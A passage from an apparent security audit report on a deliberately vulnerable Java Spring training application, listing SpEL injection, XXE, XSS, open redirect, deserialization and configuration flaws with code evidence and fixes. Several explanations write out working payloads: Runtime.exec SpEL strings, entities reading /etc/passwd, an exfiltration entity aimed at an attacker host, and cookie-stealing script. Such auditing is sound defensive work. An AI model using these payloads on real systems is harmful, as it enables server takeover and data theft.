- **Explanation**: The raw, attacker-controlled request parameter `value` is parsed and evaluated as a SpEL expression using `SpelExpressionParser` with the default `StandardEvaluationContext`, which grants full access to Java types, static method invocation, and constructors. An unauthenticated attacker sends a request such as `GET /spel/vuln1?value=T(java.lang.Runtime).getRuntime().exec("calc")` (or `new java.lang.ProcessBuilder(...)`) to execute arbitrary operating-system commands on the server, resulting in full Remote Code Execution and complete system compromise.

### [CRITICAL] SpEL Template Expression Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:35-42`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: The attacker-supplied `value` is evaluated as a SpEL template with an explicitly created `StandardEvaluationContext`, which permits type references and static method calls. An unauthenticated attacker sends `GET /spel/vuln2?value=#{T(java.lang.Runtime).getRuntime().exec('open -a Calculator')}` to execute arbitrary commands on the host. Because the result is returned in the HTTP response, the endpoint also leaks evaluation output, enabling direct command-output exfiltration and interactive exploitation of the RCE.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open redirect via Spring view "redirect:" prefix
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-34`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name without any validation. A victim clicking `https://trusted-app/urlRedirect/redirect?url=https://evil.example.com` is redirected to the attacker-controlled site. This enables phishing that inherits the trusted domain's appearance, and leaks tokens/credentials in URLs when users follow crafted links from emails or OAuth-style flows.

### [HIGH] Open redirect via attacker-controlled `Location` header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:42-46`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The raw `url` parameter is placed directly into the `Location` header. An attacker can supply an absolute URL (`https://evil.example.com`) or a protocol-relative URL (`//evil.example.com`), and the browser will follow the 301 to the attacker's site. Because 301s are cached by browsers/proxies, a single manipulated link can persistently poison redirection for a victim. This also enables header-argument abuse since no validation or encoding is applied.

### [HIGH] Open redirect via unvalidated `sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:54-57`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `sendRedirect` is called with fully attacker-controlled input. Values like `https://evil.example.com` or `//evil.example.com` cause the client to be redirected off-site. Attackers use such endpoints in phishing campaigns because the initial link points at the legitimate domain; the impact includes credential phishing, sensitive-token leakage in the `Referer` header, and bypassing URL-reputation filters that trust the application's domain.

### [MEDIUM] Forward to user-controlled path can bypass access controls
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:66-70`
- **CWE**: CWE-552
- **Evidence**:
```java
String url = request.getParameter("url");
RequestDispatcher rd = request.getRequestDispatcher(url);
try {
    rd.forward(request, response);
```
- **Explanation**: Despite the comment claiming this is safe against external redirects, `request.getRequestDispatcher(url)` accepts arbitrary servlet-relative paths, including `../` traversal. Many security filters (authentication/authorization filters) are only applied to the `REQUEST` dispatcher type, not `FORWARD`. An attacker can therefore craft `url=/../WEB-INF/views/... ` or forward directly to protected internal resources (e.g., admin endpoints or `/WEB-INF/` files), and the container will serve them while bypassing filters that would have blocked a direct request.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS — unvalidated user input returned directly in response body
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```java
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned verbatim in the HTTP response without any output encoding. Spring returns the string as `text/html`, so an attacker who induces a victim to visit `http://host:8080/xss/reflect?xss=<script>alert(document.cookie)</script>` (e.g., via a crafted link) executes arbitrary JavaScript in the context of the application origin, enabling session/cookie theft, keylogging, or action performed as the victim. The `encode()` helper that exists in this class is never applied here.

### [HIGH] Stored XSS via attacker-controlled cookie reflected on `/xss/stored/show`
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-45, 57-58`
- **CWE**: CWE-79
- **Evidence**:
```java
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}
...
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: Step 1 stores raw, unencoded user input into a cookie (`Cookie` values are not HTML-escaped). Step 2 echoes the cookie value back into the response with no output encoding. An attacker can trigger a victim's browser to visit `/xss/stored/store?xss=<script>alert(document.cookie)</script>` and then the persistence point `/xss/stored/show`, executing attacker-controlled JavaScript in the victim's session on the application's origin. The payload persists across requests until the cookie expires, so the impact exceeds a simple reflected XSS.

### [LOW] Cookie set without `HttpOnly`/`Secure` attributes
- **File**: `src/main/java/org/joychou/controller/XSS.java:43-44`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
```
- **Explanation**: The cookie is created without setting `HttpOnly` or `Secure`. While this particular cookie intentionally holds attacker-controlled content, the pattern demonstrates cookies being set without protection flags; combined with the XSS above, any session cookies in the same deployment that lack `HttpOnly` would be readable by injected JavaScript.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unsafe XStream deserialization of attacker-controlled XML leading to RCE
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28-29`
- **CWE**: CWE-502
- **Evidence**:
```
String xml = WebUtils.getRequestBody(request);
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The unauthenticated `/xstream` endpoint deserializes the raw HTTP request body with XStream while `AnyTypePermission.ANY` explicitly whitelists **every** class for instantiation. XStream converts XML elements directly into Java object graphs, so an attacker can POST a crafted XML payload instantiating arbitrary classes with attacker-controlled fields (e.g., `ProcessBuilder`, `EventHandler`, `javax.imageio`/JNDI gadget chains such as `javax.naming.InitialContext`). On versions ≤ 1.4.6 and = 1.4.10, known public gadget chains achieve remote code execution even without `AnyTypePermission`; here the blanket permission makes **all** XStream versions exploitable, as noted in the code comment. Impact is unauthenticated remote code execution on the application server. Fix: never grant `ANY` permission; use `XStream.addPermission(NoTypePermission.NONE)` plus an explicit allow-list of the concrete types the endpoint expects, and keep XStream updated (≥ 1.4.18 secure defaults).

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XML External Entity (XXE) injection in XMLReader endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The XMLReader is created with default settings, which resolve external entities. An attacker posting a crafted XML document (e.g., a DOCTYPE declaring an entity pointing at `file:///etc/passwd` or an internal URL) to `/xxe/xmlReader/vuln` can read arbitrary local files or perform internal network requests (SSRF). No DTD/external-entity features are disabled.

### [HIGH] XML External Entity (XXE) injection in SAXBuilder (JDOM) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` defaults to resolving external entities. Attack data posted to `/xxe/SAXBuilder/vuln` allows arbitrary local file disclosure and SSRF via DOCTYPE/ENTITY declarations.

### [HIGH] XML External Entity (XXE) injection in SAXReader (dom4j) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: `SAXReader` resolves external entities by default. Attacker-supplied XML with an entity referencing `file://` or `http://` targets enables arbitrary file read and SSRF at `/xxe/SAXReader/vuln`.

### [HIGH] XML External Entity (XXE) injection in SAXParser endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: No hardening features are set on the factory, so external general and parameter entities are resolved, allowing arbitrary file disclosure and SSRF via `/xxe/SAXParser/vuln`.

### [HIGH] XML External Entity (XXE) injection in Apache Commons Digester endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: `Digester` internally uses a default (non-hardened) SAX parser, so DOCTYPE and external ENTITY declarations in the POST body to `/xxe/Digester/vuln` are resolved, enabling file read and SSRF.

### [HIGH] XXE with response echo in DocumentBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-255`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
...
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
...
return buf.toString();
```
- **Explanation**: The parser resolves external entities and, worse, the expanded node content is returned directly in the HTTP response, making this a fully non-blind XXE. An attacker can POST XML such as `<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><x>&xxe;</x>` to `/xxe/DocumentBuilder/vuln` and read the file contents directly in the response, or use `http://` entities for internal-network SSRF.

### [HIGH] XInclude attack enabled in DocumentBuilder XInclude endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```java
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The factory is explicitly made XInclude-aware with no DTD/entity restrictions. An attacker can supply an `<xi:include href="file:///etc/passwd">` element (or remote URL) in the body posted to `/xxe/DocumentBuilder/xinclude/vuln` to read local files or reach internal services via XInclude expansion.

### [HIGH] XML External Entity (XXE) injection in XMLReader-from-SAXParser endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The underlying XMLReader is unhardened, so external entities in the POST body to `/xxe/XMLReader/vuln` are resolved, allowing arbitrary file read and internal SSRF.

### [HIGH] XML External Entity (XXE) injection in DocumentHelper (dom4j) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` resolves external entities on dom4j versions < 2.1.1 (the in-file comment itself acknowledges this is the vulnerable pattern requiring an upgrade to fix). A POST to `/xxe/DocumentHelper/vuln` with an ENTITY referencing a `file://` or `http://` URI yields local file disclosure and SSRF.

### [HIGH] XXE via Spring XMLBeam projection (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-427`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
    ...
@ProjectedPayload
public interface UserPayload {
    @XBRead("//userName")
    String getUserName();
}
```
- **Explanation**: This is the documented CVE-2018-1259 pattern: Spring Data Commons' XMLBeam-based `@ProjectedPayload` evaluation processes request bodies with an XML parser that resolves external entities on affected versions. An attacker posting a DOCTYPE/ENTITY payload to `/xxe/xmlbeam/vuln` can have the entity contents substituted into `userName` and echoed back in the `hello, %s!` response, giving direct (non-blind) disclosure of arbitrary local files and SSRF against internal services.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) injection via malicious XLSX upload
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
public String ooxml_xxe(MultipartFile file) throws IOException {
    XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts a user-supplied file upload and parses it with Apache POI's `XSSFWorkbook`. In poi-ooxml versions 3.14 and below (the code comments explicitly confirm the vulnerable dependency is in use: "3.10 or below exist xxe vuln... So 3.15 or above is safe version"), the OOXML parser resolves external entities inside the package's XML parts (e.g., `[Content_Types].xml`). An attacker uploads a crafted `.xlsx` containing a DTD with an external entity (`file:///etc/passwd`, `http://attacker/...`, or `jar://` for blind exfiltration), which the parser resolves — leading to arbitrary local file read, internal SSRF/port scanning from the server, and denial of service (billion laughs, present up to POI 3.14). Depending on how parsing errors or parsed values are surfaced in the response, extracted file contents can be exfiltrated (in-band or out-of-band). The fix is to upgrade poi-ooxml to ≥ 3.15 or explicitly disable DTDs/external entities, neither of which is done here.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) Injection via malicious XLSX upload
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The endpoint accepts an attacker-controlled XLSX file and passes it directly to `com.monitorjbl.xlsx.StreamingReader`. An XLSX file is a ZIP archive containing XML parts (e.g., `xl/workbook.xml`, `xl/sharedStrings.xml`). Versions of xlsx-streamer prior to 2.1.0 parse these embedded XML documents with a default SAX/XML parser that does not disable external entity resolution (no `FEATURE_SECURE_PROCESSING`, `disallow-doctype-decl`, or custom `EntityResolver`). An attacker crafts a workbook whose XML declares an external entity, e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or an `http://` URL, and the parser resolves it while processing the sheet, allowing arbitrary local file read, internal SSRF against intranet services, and, with certain parser/parser-version combinations, potential file exfiltration in the parsed output or error messages. The class comment and `Fix:` note (update xlsx-streamer to 2.1.0+) explicitly confirm the vulnerable dependency usage. Impact: disclosure of sensitive files (credentials, configuration), SSRF to internal endpoints, and possible denial of service via entity expansion ("billion laughs").

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Plaintext hardcoded in-memory credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:112-114`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
.inMemoryAuthentication()
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Account passwords are hardcoded in plaintext in source code. Anyone with access to the repository, built artifacts, or decompiled classes obtains valid credentials — including the `admin` account with the `ADMIN` role. Additionally, no `PasswordEncoder` is configured, so Spring Security treats the values as plaintext and, in modern versions, may reject or log them; the accounts are also never rotated. These credentials should be moved to a secret store/externalized configuration and hashed with BCrypt.

### [HIGH] CSRF protection disabled by insecure default
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-32`
- **CWE**: CWE-352 (Cross-Site Request Forgery) / CWE-1188 (Insecure Default Initialization)
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
```
- **Explanation**: The CSRF toggle defaults to `false` when the property `joychou.security.csrf.enabled` is missing from configuration. If it is unset in any environment, the matcher always returns `false` and CSRF protection is silently disabled for the whole application, allowing an attacker to forge authenticated state-changing requests (POST, etc.) via a victim's browser. A security control must default to enabled (fail-safe), not disabled.

### [HIGH] Authentication/authorization bypass via RegexRequestMatcher (CVE-2022-22978 vulnerable pattern)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863 (Incorrect Authorization) / CWE-1390 (Vulnerable Dependency)
- **Evidence**:
```java
// CVE-2022-22978漏洞代码
.regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: The code itself acknowledges it reproduces CVE-2022-22978. `RegexRequestMatcher` matching was vulnerable when the pattern contains `.` and the request path can be made to fail the regex match (e.g. by injecting a newline, `/black_path%0a…`), causing the security rule to be skipped for that request. This lets an attacker bypass the `denyAll()` protection on `/black_path*` and reach handlers that were intended to be universally forbidden. The fix requires upgrading Spring Security to a patched version (5.5.8/5.6.4/5.7.1+) and avoiding `.` in `regexMatchers` patterns; `antMatchers("/black_path/**").denyAll()` is safe here.

### [LOW] CORS origin whitelist entry missing scheme never matches
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97`
- **CWE**: CWE-346 (Origin Validation Error) — misconfiguration weakening intended origin policy
- **Evidence**:
```java
allowOrigins.add("joychou.org");
```
- **Explanation**: The CORS entry is added without a scheme (`joychou.org`), so it can never equal the `Origin` header value browsers send (`https://joychou.org`). As a result, the intended trusted origin is silently not allowed while `allowCredentials(true)` is enabled for the endpoint. This is an origin-validation misconfiguration: the effective policy differs from the intended one, and if a developer later "fixes" it by switching to `setAllowedOriginPatterns("joychou.org")` with credentials allowed, any subdomain (including a compromised one) would be able to make credentialed cross-origin requests. Origins must always include the scheme.

## src/main/resources/logback-online.xml

### [LOW] JMX Configurator enabled exposes runtime logging control via JMX
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-732 (Incorrect Permission Assignment for Critical Resource)
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: The `<jmxConfigurator/>` directive registers a Logback `JMXConfigurator` MBean in the platform MBean server. Through this MBean, any client with JMX access can, at runtime, change logger levels, reload the logging configuration from an attacker-chosen URL (via `reloadByURL`), or modify the configuration file path (`reloadByResourceName`). If the application runs with a remotely accessible JMX connector (common in production images with `-Dcom.sun.management.jmxremote.port=...` enabled for monitoring, or behind a misconfigured Jolokia/agent endpoint reachable by attackers), an attacker can abuse `reloadByURL` to point Logback at a malicious configuration (JNDI lookups in older Logback versions, or loading arbitrary external config) and tamper with audit logging — disabling or redirecting the logs that record security-relevant events. Unless JMX monitoring of Logback is explicitly required, this directive should be removed.
